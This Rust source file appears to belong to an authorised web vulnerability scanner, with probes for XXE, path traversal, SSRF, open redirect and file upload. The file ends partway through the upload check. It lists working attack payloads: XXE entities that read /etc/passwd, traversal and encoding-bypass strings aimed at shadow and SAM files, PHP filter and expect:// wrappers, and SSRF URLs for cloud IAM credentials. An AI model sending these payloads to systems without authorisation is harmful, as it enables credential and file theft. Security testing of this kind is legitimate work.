use super::*;

pub(super) async fn check_xxe(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
    oob_base_url: Option<&str>,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Generic XXE payloads -- Unix, Windows, SOAP-wrapped
    let unix_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]><r>&f;</r>";
    let win_payload   = "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///c:/windows/win.ini\">]><r>&f;</r>";
    let soap_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]>\
<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\">\
<soapenv:Body><r>&f;</r></soapenv:Body></soapenv:Envelope>";

    let unix_sigs: &[&str] = &[
        "root:x:0:0:",
        "/bin/bash",
        "/bin/sh",
        "nobody:x:",
        "daemon:x:",
    ];
    let win_sigs: &[&str] = &["[fonts]", "[extensions]", "for 16-bit app support"];
    // Error signatures that prove the parser IS processing external entities (blind XXE signal)
    let dtd_error_sigs: &[&str] = &[
        "external entity",
        "dtd not allowed",
        "DOCTYPE is disallowed",
        "access to external",
        "external subset",
        "entity was declared",
        "xerces",
        "xml parse error",
        "xmlexception",
    ];

    // Known XML/SOAP/REST endpoint paths
    let xml_paths = [
        "/api",
        "/api/v1",
        "/api/v2",
        "/api/v3",
        "/soap",
        "/ws",
        "/wsdl",
        "/service",
        "/services",
        "/xml",
        "/rpc",
        "/data",
        "/upload",
        "/import",
        "/parse",
        "/convert",
        "/process",
    ];

    // Build target list: known paths + crawled URLs that look like API endpoints
    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for path in &xml_paths {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }

    for url in crawled_urls {
        let path = url.path().to_lowercase();
        if (path.contains("/api")
            || path.contains("/soap")
            || path.contains("/ws/")
            || path.contains("/rpc")
            || path.contains("/xml")
            || path.contains("/rest")
            || path.contains("/service"))
            && seen.insert(url.to_string())
        {
            targets.push(url.clone());
        }
    }

    // (payload_body, content_type)
    let probes: &[(&str, &str)] = &[
        (unix_payload, "application/xml"),
        (unix_payload, "text/xml"),
        (win_payload, "application/xml"),
        (soap_payload, "application/soap+xml"),
    ];

    'outer: for target in &targets {
        for (payload, content_type) in probes {
            let Ok(resp) = client
                .post(target.clone())
                .header("Content-Type", *content_type)
                .body(*payload)
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            let headers = resp.headers().clone();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            let body_lower = body.to_lowercase();

            // High confidence: file content visible in response
            for sig in unix_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///etc/passwd".into()),
                        "active probe",
                        format!(
                            "XXE confirmed: /etc/passwd content leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    if let Some(f) = findings.last_mut() {
                        f.evidence_request = Some(format_probe_request("POST", target, Some(payload)));
                        f.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
                    }
                    break 'outer;
                }
            }
            for sig in win_sigs {
                if body_lower.contains(sig) {
                    let idx = body_lower.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 120).min(body.len());
                    findings.push(finding(
                        rule,
                        target,
                        Some("file:///c:/windows/win.ini".into()),
                        "active probe",
                        format!(
                            "XXE confirmed (Windows): win.ini leaked, found '{sig}': ...{}...",
                            sample(&body[start..end], 180)
                        ),
                    ));
                    if let Some(f) = findings.last_mut() {
                        f.evidence_request = Some(format_probe_request("POST", target, Some(payload)));
                        f.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
                    }
                    break 'outer;
                }
            }

            // Medium confidence: parser error proves entity processing is enabled
            for sig in dtd_error_sigs {
                if body_lower.contains(sig) {
                    findings.push(finding(
                        rule, target, Some("DTD processing detected".into()), "active probe",
                        format!(
                            "XXE (error-based): XML parser processes external entities -- '{sig}' in response. \
Blind XXE via out-of-band channel likely exploitable."
                        ),
                    ));
                    if let Some(f) = findings.last_mut() {
                        f.evidence_request = Some(format_probe_request("POST", target, Some(payload)));
                        f.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
                    }
                    break 'outer;
                }
            }
        }
    }

    // Blind XXE via external DTD: only tried when the checks above found
    // nothing (purely additive) and a self-hosted OOB listener is
    // configured. A parser that processes the external DTD reference will
    // fetch it from us even when the response body never reflects anything,
    // which is a real confirmation rather than the error-message inference
    // the "DTD processing detected" tier above relies on. Capped to the
    // first 3 targets to bound the extra request volume.
    if findings.is_empty() {
        if let Some(oob_base) = oob_base_url {
            for target in targets.iter().take(3) {
                let token = crate::oob::generate_oob_token();
                let dtd_payload = format!(
                    "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % x SYSTEM \"{oob_base}/oob/dtd/{token}\"> %x;]><r>oob</r>"
                );
                if client
                    .post(target.clone())
                    .header("Content-Type", "application/xml")
                    .body(dtd_payload)
                    .send()
                    .await
                    .is_err()
                {
                    continue;
                }
                let mut pending = finding(
                    rule,
                    target,
                    Some("external DTD (OOB pending)".into()),
                    "active probe (OOB pending)",
                    "Blind XXE probe: external DTD reference pointed at an out-of-band listener, awaiting confirmation.".to_string(),
                );
                pending.oob_token = Some(token);
                findings.push(pending);
            }
        }
    }

    findings
}

// --- Path Traversal / LFI ---

pub(super) async fn check_path_traversal(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // (payload, "unix"|"win"|"php"|"any")
    let payloads: &[(&str, &str)] = &[
        // --- Unix basic ---
        ("../etc/passwd", "unix"),
        ("../../etc/passwd", "unix"),
        ("../../../etc/passwd", "unix"),
        ("../../../../etc/passwd", "unix"),
        ("../../../../../etc/passwd", "unix"),
        ("/etc/passwd", "unix"),
        // --- Single URL-encoding (%2F) ---
        ("..%2F..%2F..%2F..%2Fetc%2Fpasswd", "unix"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "unix"),
        ("%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", "unix"),
        // --- Double URL-encoding (%252F) ---
        ("..%252F..%252F..%252F..%252Fetc%252Fpasswd", "unix"),
        (
            "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "unix",
        ),
        // --- Overlong / Unicode slash bypasses ---
        ("..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", "unix"),
        (
            "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd",
            "unix",
        ),
        // --- Path obfuscation ---
        ("....//....//....//....//etc//passwd", "unix"),
        ("..././..././..././..././etc/passwd", "unix"),
        ("....\\//....\\//....\\//etc//passwd", "unix"),
        (".%2e/.%2e/.%2e/.%2e/etc/passwd", "unix"),
        ("%2e./%2e./%2e./%2e./etc/passwd", "unix"),
        // --- Null-byte truncation (extension bypass) ---
        ("../../../../etc/passwd%00", "unix"),
        ("../../../../etc/passwd%00.jpg", "unix"),
        ("../../../../etc/passwd\0.png", "unix"),
        // --- Linux sensitive files ---
        ("../../../../etc/shadow", "unix"),
        ("../../../../etc/hosts", "unix"),
        ("../../../../etc/issue", "unix"),
        ("../../../../proc/self/environ", "unix"),
        ("../../../../proc/self/cmdline", "unix"),
        ("../../../../proc/version", "unix"),
        ("../../../../proc/net/tcp", "unix"),
        // --- PHP stream wrappers ---
        (
            "php://filter/convert.base64-encode/resource=/etc/passwd",
            "php",
        ),
        (
            "php://filter/read=convert.base64-encode/resource=/etc/passwd",
            "php",
        ),
        (
            "php://filter/convert.base64-encode/resource=../../config.php",
            "php",
        ),
        ("expect://id", "php"),
        // --- Windows basic ---
        ("../../../../windows/win.ini", "win"),
        ("..\\..\\..\\..\\windows\\win.ini", "win"),
        ("..%5C..%5C..%5C..%5Cwindows%5Cwin.ini", "win"),
        // --- Windows double-encoding ---
        ("..%255C..%255C..%255C..%255Cwindows%255Cwin.ini", "win"),
        // --- Windows overlong backslash ---
        ("..%c0%5c..%c0%5c..%c0%5cwindows%c0%5cwin.ini", "win"),
        // --- Windows absolute paths ---
        ("C:\\windows\\win.ini", "win"),
        ("C:/windows/win.ini", "win"),
        ("C:\\boot.ini", "win"),
        ("..\\..\\..\\..\\boot.ini", "win"),
        // --- Windows system files ---
        ("../../../../windows/system32/drivers/etc/hosts", "win"),
        ("../../../../windows/system32/config/SAM", "win"),
    ];

    let unix_sigs: &[(&str, &str)] = &[
        ("root:x:0:0:", "unix-passwd"),
        ("root:0:0:", "unix-passwd"),
        ("/bin/bash", "unix-passwd"),
        ("/bin/sh", "unix-passwd"),
        ("nobody:x:", "unix-passwd"),
        ("daemon:x:", "unix-passwd"),
        ("root:$", "unix-shadow"), // /etc/shadow
        ("127.0.0.1\tlocalhost", "unix-hosts"),
        ("DOCUMENT_ROOT=", "environ"),
        ("PWD=/", "environ"),
        ("PATH=/", "environ"),
        ("Linux version ", "proc-version"),
        ("tcp_wrappers", "proc-net"),
    ];
    let win_sigs: &[(&str, &str)] = &[
        ("[fonts]", "win-ini"),
        ("[extensions]", "win-ini"),
        ("[mci extensions]", "win-ini"),
        ("for 16-bit app support", "win-ini"),
        ("[boot loader]", "boot-ini"),
        ("operating systems", "boot-ini"),
    ];
    // PHP base64 filter returns a long base64 blob (>100 chars, only base64 chars)
    let php_b64_re = regex::Regex::new(r"[A-Za-z0-9+/]{60,}={0,2}").expect("regex");

    // File/path-like param names to prioritise
    let file_param_names = [
        "file", "path", "page", "template", "include", "document", "folder", "dir", "load", "read",
        "view", "content", "src", "source", "download", "filename", "filepath", "f", "doc", "name",
        "resource", "module", "cat", "lang", "locale", "layout", "action",
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, v) in &pairs {
            let k_lower = k.to_lowercase();
            if file_param_names.iter().any(|fp| k_lower.contains(fp))
                || v.contains('/')
                || v.contains('\\')
                || v.ends_with(".php")
                || v.ends_with(".html")
                || v.ends_with(".txt")
                || v.ends_with(".tpl")
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }

    append_common_param_cases(&mut cases, base_url, crawled_urls, &file_param_names, 8, 5);
    // Cap at 40 cases to avoid scan timeout
    cases.truncate(40);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        for (payload, kind) in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if status == 404 {
                continue;
            }
            let headers = resp.headers().clone();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let body = String::from_utf8_lossy(&bytes[..cap]);

            match *kind {
                "unix" | "php" => {
                    for (sig, sig_type) in unix_sigs {
                        if body.contains(sig) {
                            let idx = body.find(sig).unwrap_or(0);
                            let start = idx.saturating_sub(20);
                            let end = (idx + 120).min(body.len());
                            findings.push(finding(
                                rule, &probe_url, Some(probe_key.clone()), "active probe",
                                format!("Path traversal/LFI ({sig_type}) via '{probe_key}={payload}': signature '{sig}' found: ...{}...", sample(&body[start..end], 180)),
                            ));
                            if let Some(f) = findings.last_mut() {
                                f.evidence_request = Some(format_probe_request("GET", &probe_url, None));
                                f.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
                            }
                            break 'outer;
                        }
                    }
                    // PHP wrapper -- long base64 blob in response body
                    if *kind == "php" && status == 200 && php_b64_re.is_match(&body) {
                        findings.push(finding(
                            rule, &probe_url, Some(probe_key.clone()), "active probe",
                            format!("PHP stream wrapper accepted: '{probe_key}={payload}' returned base64-encoded file content (php://filter)"),
                        ));
                        if let Some(f) = findings.last_mut() {
                            f.evidence_request = Some(format_probe_request("GET", &probe_url, None));
                            f.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
                        }
                        break 'outer;
                    }
                }
                "win" => {
                    let body_lower = body.to_lowercase();
                    for (sig, sig_type) in win_sigs {
                        if body_lower.contains(sig) {
                            let idx = body_lower.find(sig).unwrap_or(0);
                            let start = idx.saturating_sub(20);
                            let end = (idx + 120).min(body.len());
                            findings.push(finding(
                                rule, &probe_url, Some(probe_key.clone()), "active probe",
                                format!("Path traversal/LFI (Windows, {sig_type}) via '{probe_key}={payload}': ...{}...", sample(&body[start..end], 180)),
                            ));
                            if let Some(f) = findings.last_mut() {
                                f.evidence_request = Some(format_probe_request("GET", &probe_url, None));
                                f.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
                            }
                            break 'outer;
                        }
                    }
                }
                _ => {}
            }
        }
    }

    findings
}

// --- SSRF probe ---

pub(super) async fn check_ssrf(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
    oob_base_url: Option<&str>,
    baseline: Option<&ResponseBaseline>,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Params commonly used to fetch remote content
    let ssrf_param_names = [
        "url", "uri", "host", "endpoint", "src", "source", "image", "link", "fetch", "request",
        "load", "target", "api", "proxy", "callback", "webhook", "data", "resource", "feed",
        "dest", "path", "to", "redirect", "return", "next", "site", "ref", "href", "action",
        "import", "upload", "download", "remote",
    ];

    // --- SSRF probe table ---
    // (inject_url, label, response_signatures, case_sensitive)
    // Ordered: highest-impact cloud metadata first, then localhost bypasses, then internal services
    let probes: &[(&str, &str, &[&str], bool)] = &[
        // --- AWS IMDSv1 ---
        (
            "http://169.254.169.254/latest/meta-data/",
            "AWS IMDSv1 metadata root",
            &[
                "ami-id",
                "instance-id",
                "security-credentials",
                "iam/",
                "local-ipv4",
                "hostname",
            ],
            false,
        ),
        (
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "AWS IAM credentials",
            &["AccessKeyId", "SecretAccessKey", "Token", "Expiration"],
            true,
        ),
        (
            "http://169.254.169.254/latest/user-data",
            "AWS user-data",
            &["#!/bin", "cloud-init", "Content-Type: multipart"],
            true,
        ),
        // --- AWS DNS bypass (blocks 169.254.x.x but not DNS) ---
        (
            "http://169.254.169.254.nip.io/latest/meta-data/",
            "AWS IMDSv1 via nip.io DNS bypass",
            &["ami-id", "instance-id", "iam/"],
            false,
        ),
        // --- GCP metadata ---
        (
            "http://metadata.google.internal/computeMetadata/v1/",
            "GCP metadata (v1)",
            &["computeMetadata", "project", "instance"],
            true,
        ),
        (
            "http://169.254.169.254/computeMetadata/v1/",
            "GCP metadata via link-local IP",
            &["computeMetadata", "project"],
            true,
        ),
        (
            "http://metadata.google.internal/",
            "GCP metadata root",
            &["computeMetadata"],
            true,
        ),
        // --- Azure IMDS ---
        (
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "Azure IMDS",
            &[
                "azEnvironment",
                "location",
                "vmId",
                "subscriptionId",
                "resourceId",
            ],
            true,
        ),
        // --- DigitalOcean ---
        (
            "http://169.254.169.254/metadata/v1.json",
            "DigitalOcean metadata",
            &["droplet_id", "hostname", "public_keys", "region"],
            true,
        ),
        // --- Alibaba Cloud ---
        (
            "http://100.100.100.200/latest/meta-data/",
            "Alibaba Cloud metadata",
            &["instance-id", "eipv4", "region-id"],
            false,
        ),
        // --- OpenStack ---
        (
            "http://169.254.169.254/openstack/",
            "OpenStack metadata",
            &["content_id", "uuid", "availability_zone"],
            false,
        ),
        // --- Localhost -- standard ---
        (
            "http://127.0.0.1/",
            "localhost (127.0.0.1)",
            &["apache", "nginx", "iis", "tomcat", "x-powered-by"],
            false,
        ),
        (
            "http://localhost/",
            "localhost (hostname)",
            &["apache", "nginx", "iis", "tomcat"],
            false,
        ),
        // --- Localhost -- IP representation bypasses ---
        // Bypass WAFs/filters that only block "127.0.0.1" or "localhost"
        (
            "http://127.1/",
            "localhost short-form (127.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://127.0.1/",
            "localhost variant (127.0.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0/",
            "localhost 0",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0.0.0.0/",
            "all-interfaces (0.0.0.0)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://2130706433/",
            "localhost decimal (2130706433)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0x7f000001/",
            "localhost hex (0x7f000001)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://0177.0.0.1/",
            "localhost octal (0177.0.0.1)",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://[::1]/",
            "localhost IPv6 ([::1])",
            &["apache", "nginx", "iis"],
            false,
        ),
        (
            "http://[0:0:0:0:0:0:0:1]/",
            "localhost full IPv6",
            &["apache", "nginx", "iis"],
            false,
        ),
        // URL encoding of @-bypass (some parsers treat before @ as credentials)
        (
            "http://127.0.0.1@evil.com/",
            "localhost @-bypass",
            &["apache", "nginx", "iis"],
            false,
        ),
        // --- Internal services -- specific signatures ---
        (
            "http://127.0.0.1:8080/",
            "localhost:8080",
            &["apache", "nginx", "tomcat", "jetty", "x-powered-by: spring"],
            false,
        ),
        (
            "http://127.0.0.1:8443/",
            "localhost:8443",
            &["apache", "nginx", "ssl_error", "certificate"],
            false,
        ),
        (
            "http://127.0.0.1:3000/",
            "localhost:3000 (Node/Rails/dev)",
            &["\"ok\"", "\"status\"", "rails", "express", "sinatra"],
            false,
        ),
        (
            "http://127.0.0.1:8000/",
            "localhost:8000 (Django/Flask)",
            &["django", "flask", "werkzeug", "x-powered-by"],
            false,
        ),
        (
            "http://127.0.0.1:9200/",
            "Elasticsearch (9200)",
            &["cluster_name", "elasticsearch", "\"name\"", "version"],
            false,
        ),
        (
            "http://127.0.0.1:9200/_cat/indices",
            "Elasticsearch index list",
            &["green", "yellow", "red", "index", "docs.count"],
            false,
        ),
        (
            "http://127.0.0.1:6379/",
            "Redis (6379)",
            &["-ERR", "+PONG", "redis_version", "WRONGTYPE"],
            true,
        ),
        (
            "http://127.0.0.1:27017/",
            "MongoDB (27017)",
            &["MongoDB", "ismaster", "you need to enable it"],
            true,
        ),
        (
            "http://127.0.0.1:5432/",
            "PostgreSQL (5432)",
            &["PostgreSQL", "pg_hba.conf", "FATAL"],
            true,
        ),
        (
            "http://127.0.0.1:11211/",
            "Memcached (11211)",
            &["VERSION", "STAT pid", "END\r\n"],
            true,
        ),
        (
            "http://127.0.0.1:4444/",
            "common debug port (4444)",
            &["<html", "{\"", "connected"],
            false,
        ),
        // --- Protocol bypasses ---
        // file:// -- server fetches local file, response leaks content
        (
            "file:///etc/passwd",
            "file-scheme /etc/passwd",
            &["root:x:0:0:", "/bin/bash", "nobody:x:"],
            false,
        ),
        (
            "file:///etc/hosts",
            "file-scheme /etc/hosts",
            &["127.0.0.1", "localhost"],
            false,
        ),
        (
            "file:///windows/win.ini",
            "file-scheme win.ini",
            &["[fonts]", "[extensions]", "for 16-bit"],
            false,
        ),
        (
            "file://localhost/etc/passwd",
            "file-scheme with localhost",
            &["root:x:0:0:", "/bin/bash"],
            false,
        ),
        // --- Internal network ranges ---
        (
            "http://192.168.1.1/",
            "gateway 192.168.1.1",
            &["router", "gateway", "admin", "login", "firmware"],
            false,
        ),
        (
            "http://192.168.0.1/",
            "gateway 192.168.0.1",
            &["router", "gateway", "admin", "login", "firmware"],
            false,
        ),
        (
            "http://10.0.0.1/",
            "internal 10.0.0.1",
            &["router", "gateway", "admin", "login"],
            false,
        ),
    ];

    let mut cases: Vec<ProbeCase> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, v) in &pairs {
            let k_lower = k.to_lowercase();
            if ssrf_param_names.iter().any(|p| k_lower.contains(p))
                || v.starts_with("http://")
                || v.starts_with("https://")
                || v.starts_with("ftp://")
            {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }

    append_common_param_cases(&mut cases, base_url, crawled_urls, &ssrf_param_names, 4, 4);

    // Cap cases to avoid long scan times -- prefer crawled URL params (they're real)
    cases.truncate(8);

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // Control response: this exact URL/params but *without* the SSRF
        // payload injected -- what the app returns when the parameter isn't
        // actually driving an outbound request. If an injected-payload
        // response looks the same as this, the app isn't reflecting the
        // payload differently, so any signature "match" below is almost
        // certainly generic page content (e.g. a catch-all SPA shell that
        // happens to contain a signature word like "index"), not proof of a
        // real outbound fetch. Falls back to the scan-wide 404 baseline if
        // this fetch itself fails. See `ResponseBaseline`'s doc comment for
        // the real-world false positive (Elasticsearch signatures "red"/
        // "index" matching a homepage) that motivated this.
        let case_control = ResponseBaseline::fetch_url(client, url).await;
        let control = case_control.as_ref().or(baseline);

        for (inject_url, probe_name, sigs, case_sensitive) in probes {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, inject_url);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            // Accept 200, 403, 500 -- server may return error but still leak content
            if status == 404 || status == 400 {
                continue;
            }
            let headers = resp.headers().clone();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes);
            let raw = String::from_utf8_lossy(&bytes[..cap]);
            let body_cmp: std::borrow::Cow<str> = if *case_sensitive {
                std::borrow::Cow::Borrowed(&raw)
            } else {
                std::borrow::Cow::Owned(raw.to_lowercase())
            };

            if let Some(match_info) = ssrf_signature_match(&body_cmp, sigs, *case_sensitive) {
                let content_type = header_value(&headers, "content-type").unwrap_or_default();
                let looks_like_page_noise = control
                    .map(|c| looks_like_baseline_response(status, &content_type, &raw, c))
                    .unwrap_or(false);
                if looks_like_page_noise {
                    continue;
                }
                let first_sig = match_info
                    .split(',')
                    .next()
                    .map(str::trim)
                    .unwrap_or_default();
                let first_sig_cmp = if *case_sensitive {
                    first_sig.to_string()
                } else {
                    first_sig.to_lowercase()
                };
                let idx = body_cmp.find(first_sig_cmp.as_str()).unwrap_or(0);
                let start = idx.saturating_sub(30);
                let end = (idx + 120).min(raw.len());
                findings.push(finding(
                    rule, &probe_url, Some(probe_key.clone()), "active probe",
                    format!(
                        "SSRF confirmed: '{probe_key}' accepted '{inject_url}' ({probe_name}), response contains metadata/service signatures [{match_info}]: ...{}...",
                        sample(&raw[start..end], 200)
                    ),
                ));
                if let Some(f) = findings.last_mut() {
                    f.evidence_request = Some(format_probe_request("GET", &probe_url, None));
                    f.evidence_response = Some(format_probe_response(status, &headers, &raw, 2000));
                }
                break 'outer;
            }
        }
    }

    // Blind SSRF via out-of-band callback: only tried when the in-band
    // heuristics above found nothing (so this is purely additive) and a
    // self-hosted OOB listener is configured. A target that fetches the
    // callback URL proves it made the outbound request even when nothing
    // it returns is reflected back to us. Capped to the first 4 cases to
    // bound the extra request volume against the target.
    if findings.is_empty() {
        if let Some(oob_base) = oob_base_url {
            for (url, orig_pairs, probe_key) in cases.iter().take(4) {
                let token = crate::oob::generate_oob_token();
                let callback_url = format!("{oob_base}/oob/cb/{token}");
                let probe_url = build_probe_url(url, orig_pairs, probe_key, &callback_url);
                if client.get(probe_url.clone()).send().await.is_err() {
                    continue;
                }
                let mut pending = finding(
                    rule,
                    &probe_url,
                    Some(probe_key.clone()),
                    "active probe (OOB pending)",
                    format!(
                        "Blind SSRF probe: '{probe_key}' was set to an out-of-band callback URL, awaiting confirmation."
                    ),
                );
                pending.oob_token = Some(token);
                findings.push(pending);
            }
        }
    }

    findings
}

fn ssrf_signature_match(body: &str, signatures: &[&str], case_sensitive: bool) -> Option<String> {
    let matches = signatures
        .iter()
        .filter(|sig| {
            let needle = if case_sensitive {
                (*sig).to_string()
            } else {
                sig.to_lowercase()
            };
            body.contains(needle.as_str())
        })
        .copied()
        .collect::<Vec<_>>();

    if matches.len() >= 2 {
        return Some(matches.join(", "));
    }

    let only = matches.first().copied()?;
    if is_strong_ssrf_signature(only) {
        Some(only.to_string())
    } else {
        None
    }
}

fn is_strong_ssrf_signature(signature: &str) -> bool {
    matches!(
        signature,
        "AccessKeyId"
            | "SecretAccessKey"
            | "security-credentials"
            | "computeMetadata"
            | "azEnvironment"
            | "vmId"
            | "subscriptionId"
            | "resourceId"
            | "droplet_id"
            | "public_keys"
            | "content_id"
            | "uuid"
            | "root:x:0:0:"
            | "/bin/bash"
            | "[fonts]"
            | "-ERR"
            | "+PONG"
            | "redis_version"
            | "MongoDB"
            | "PostgreSQL"
            | "pg_hba.conf"
            | "FATAL"
    )
}

pub(super) async fn check_open_redirect(
    _client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Option<ScanFinding> {
    let probe_target = "https://evil.rulescan-probe.invalid/";
    let default_params = vec![
        "next",
        "url",
        "redirect",
        "return",
        "returnTo",
        "goto",
        "dest",
        "destination",
        "redirect_uri",
        "callback",
        "rurl",
        "target",
        "to",
        "link",
        "forward",
        "path",
        "continue",
        "success_url",
        "return_url",
        "redirect_url",
        "back",
    ];
    let redirect_params: Vec<&str> = rule
        .params
        .get("params")
        .and_then(|v| v.as_array())
        .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
        .unwrap_or(default_params);

    let no_follow = reqwest::Client::builder()
        .redirect(Policy::none())
        .timeout(Duration::from_secs(10))
        .user_agent("RuleScan/0.1 authorized-security-assessment")
        .build()
        .ok()?;

    // Probe params already found on crawled pages (most likely to be real redirects)
    for url in crawled_urls {
        let orig_pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (probe_key, _) in &orig_pairs {
            if !redirect_params
                .iter()
                .any(|p| p.eq_ignore_ascii_case(probe_key))
            {
                continue;
            }
            let mut probe_url = url.clone();
            {
                let mut qp = probe_url.query_pairs_mut();
                qp.clear();
                for (k, v) in &orig_pairs {
                    qp.append_pair(k, if k == probe_key { probe_target } else { v });
                }
            }
            let Ok(resp) = no_follow.get(probe_url.clone()).send().await else {
                continue;
            };
            let status = resp.status().as_u16();
            if (301..=308).contains(&status) {
                let headers = resp.headers().clone();
                if let Some(loc) = header_value(&headers, "location") {
                    if loc.contains("evil.rulescan-probe.invalid") {
                        let mut f = finding(
                            rule,
                            url,
                            Some(probe_key.clone()),
                            "active probe",
                            format!("Parameter '{probe_key}' on {url} redirected to: {loc}"),
                        );
                        f.evidence_request = Some(format_probe_request("GET", &probe_url, None));
                        f.evidence_response = Some(format_probe_response(status, &headers, "", 2000));
                        return Some(f);
                    }
                }
            }
        }
    }

    // Fallback: inject redirect params into base URL
    for param in &redirect_params {
        let mut probe_url = base_url.clone();
        probe_url.query_pairs_mut().append_pair(param, probe_target);
        let Ok(response) = no_follow.get(probe_url.clone()).send().await else {
            continue;
        };
        let status = response.status().as_u16();
        if (301..=308).contains(&status) {
            let headers = response.headers().clone();
            if let Some(location) = header_value(&headers, "location") {
                if location.contains("evil.rulescan-probe.invalid") {
                    let mut f = finding(
                        rule,
                        base_url,
                        Some((*param).to_string()),
                        "active probe",
                        format!(
                            "Parameter '{param}' reflected external domain in Location: {location}"
                        ),
                    );
                    f.evidence_request = Some(format_probe_request("GET", &probe_url, None));
                    f.evidence_response = Some(format_probe_response(status, &headers, "", 2000));
                    return Some(f);
                }
            }
        }
    }

    None
}

pub(super) async fn check_file_upload(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();


    let known_upload_paths = [
        "/upload",
        "/api/upload",
        "/file/upload",
        "/files/upload",
        "/image/upload",
        "/api/files",
        "/media/upload",
        "/attachments",
    ];
    let mut upload_endpoints: Vec<Url> = Vec::new();
    for url in form_actions {
        let p = url.path().to_lowercase();
        if p.contains("upload") || p.contains("file") || p.contains("media") {
            upload_endpoints.push(url.clone());
        }
    }
    for url in crawled_urls {
        let p = url.path().to_lowercase();
        if p.contains("upload") || p.contains("file") || p.contains("media") {
            upload_endpoints.push(url.clone());
        }
    }
    for path in &known_upload_paths {
        let mut url = base_url.clone();
        url.set_path(path);
        upload_endpoints.push(url);
    }
    upload_endpoints.dedup_by(|a, b| a.path() == b.path());
    upload_endpoints.truncate(8);

    let token = uuid::Uuid::new_v4().simple().to_string();
    for endpoint in &upload_endpoints {
        for (ext, content) in UPLOAD_PROBES {
            let filename = format!("rs{}.{ext}", &token[..8]);
            let part = reqwest::multipart::Part::bytes(content.as_bytes().to_vec())
                .file_name(filename.clone())
                .mime_str("application/octet-stream")
                .unwrap_or_else(|_| reqwest::multipart::Part::bytes(content.as_bytes().to_vec()));
            let form = reqwest::multipart::Form::new().part("file", part);

            let Ok(resp) = client.post(endpoint.as_str()).multipart(form).send().await else {
                continue;
            };
            if !resp.status().is_success() && !resp.status().is_redirection() {
                continue;
            }
            let location = resp
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
                .map(str::to_string);
            let body = resp.text().await.unwrap_or_default();
